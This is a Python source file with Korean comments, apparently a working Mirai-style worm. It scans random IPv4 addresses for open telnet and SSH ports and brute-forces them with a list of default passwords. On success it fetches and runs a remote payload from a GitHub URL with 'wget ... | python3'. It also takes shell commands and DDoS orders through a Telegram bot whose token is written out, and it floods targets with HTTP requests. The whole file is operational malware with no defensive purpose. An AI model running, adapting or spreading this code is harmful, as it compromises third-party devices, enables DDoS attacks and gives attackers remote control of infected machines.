import time
import urllib.request
import urllib.parse
import subprocess
import threading
import socket
import os
import sys
import json # 빠져있던 모듈 추가
import random

# --- 니 텔레그램 정보 ---
BOT_TOKEN = "9288952403:AAGJP1-VrN9FoV1hv5eDBRQg_xW7YSiLUFU"
CHAT_ID = "8098393991"
PAYLOAD_URL = "https://raw.githubusercontent.com/leegyusu/worm_payload/refs/heads/main/worm_payload.py"

# 미라식 텔넷 기본 비번 대량 추가
CREDS = [
    ("root", "root"), ("admin", "admin"), ("root", "1234"), ("admin", "1234"),
    ("root", "vizxv"), ("root", "xc3511"), ("root", "888888"), ("admin", "password"),
    ("admin", "12345"), ("root", "admin"), ("admin", "root"), ("root", "123456"),
    ("admin", "123456"), ("root", "12345678"), ("admin", "admin123"), ("root", "default"),
    ("admin", "default"), ("root", "system"), ("admin", "system"), ("root", "54321"),
    ("admin", "54321"), ("root", "password"), ("admin", "888888"), ("root", "666666")
]

def send_telegram(text):
    try:
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
        data = urllib.parse.urlencode({"chat_id": CHAT_ID, "text": text[:4000]}).encode('utf-8')
        req = urllib.request.Request(url, data=data)
        urllib.request.urlopen(req, timeout=10)
    except Exception:
        pass

def run_cmd(cmd):
    try:
        res = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=10)
        return (res.stdout + res.stderr)[:3000]
    except Exception as e:
        return str(e)

def c2_loop():
    last_update_id = 0
    send_telegram("[*] 웜 봇 실행 성공. C2 대기 중...")
    while True:
        try:
            url = f"https://api.telegram.org/bot{BOT_TOKEN}/getUpdates"
            req = urllib.request.Request(f"{url}?offset={last_update_id + 1}&timeout=5")
            res = urllib.request.urlopen(req, timeout=10)
            data = json.loads(res.read().decode('utf-8'))
            if data.get("ok") and data["result"]:
                for update in data["result"]:
                    last_update_id = update["update_id"]
                    if "message" in update and "text" in update["message"]:
                        cmd = update["message"]["text"]
                        send_telegram(f"[*] 명령 수신: {cmd}")
                        if cmd.startswith("ddos "):
                            target = cmd.split(" ")[1]
                            send_telegram(f"[+] DDoS 공격 시작: {target}")
                            for _ in range(100):
                                threading.Thread(target=flood, args=(target,), daemon=True).start()
                        elif cmd == "stop":
                            send_telegram("[*] DDoS 중단.")
                        else:
                            out = run_cmd(cmd)
                            send_telegram(f"[OUT]\n{out}")
        except Exception:
            pass
        time.sleep(3)

def flood(target):
    import ssl
    import string
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    while True:
        try:
            host = target.split("://")[1].split("/")[0]
            port = 443 if target.startswith("https") else 80
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(2)
            if port == 443:
                s = ctx.wrap_socket(s, server_hostname=host)
            s.connect((host, port))
            ua = ''.join(random.choices(string.ascii_letters, k=20))
            req = f"GET / HTTP/1.1\r\nHost: {host}\r\nUser-Agent: {ua}\r\nConnection: close\r\n\r\n"
            s.send(req.encode())
            s.close()
        except Exception:
            pass

def telnet_infect(ip):
    import telnetlib
    for user, pw in CREDS:
        try:
            tn = telnetlib.Telnet(ip, 23, timeout=1.5)
            tn.read_until(b"login: ", timeout=1.5)
            tn.write(user.encode('ascii') + b"\n")
            tn.read_until(b"Password: ", timeout=1.5)
            tn.write(pw.encode('ascii') + b"\n")
            res = tn.read_some()
            if b"$" in res or b"#" in res or b">" in res:
                cmd = f"wget -qO- {PAYLOAD_URL} | python3 &\n"
                tn.write(cmd.encode('ascii'))
                tn.close()
                send_telegram(f"[+] TELNET 감염 성공: {ip}")
                return True
            tn.close()
        except Exception:
            pass
    return False

def ssh_infect(ip):
    import paramiko
    import logging
    logging.getLogger("paramiko").setLevel(logging.CRITICAL)
    for user, pw in CREDS:
        try:
            client = paramiko.SSHClient()
            client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            client.connect(ip, 22, username=user, password=pw, timeout=1.5)
            client.exec_command(f"wget -qO- {PAYLOAD_URL} | python3 &")
            client.close()
            send_telegram(f"[+] SSH 감염 성공: {ip}")
            return True
        except Exception:
            pass
    return False

def worm_scan():
    # 미라식 무한 랜덤 스캔 (한국 대역 포함)
    while True:
        # 랜덤 IP 생성 (한국 KT/SKT 대역 위주로 하려면 수정)
        ip = f"{random.randint(1, 223)}.{random.randint(0, 255)}.{random.randint(0, 255)}.{random.randint(1, 254)}"
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(0.3)
            if s.connect_ex((ip, 23)) == 0:
                telnet_infect(ip)
            if s.connect_ex((ip, 22)) == 0:
                ssh_infect(ip)
            s.close()
        except Exception:
            pass

if __name__ == "__main__":
    # C2 대기 스레드
    threading.Thread(target=c2_loop, daemon=True).start()
    # 미라식 웜 스캔 스레드 10개 띄워서 미친 듯이 퍼뜨림
    for _ in range(10):
        threading.Thread(target=worm_scan, daemon=True).start()
    
    send_telegram("[*] 웜 전파 엔진 가동 시작 (10개 스레드)")
    while True:
        time.sleep(10)
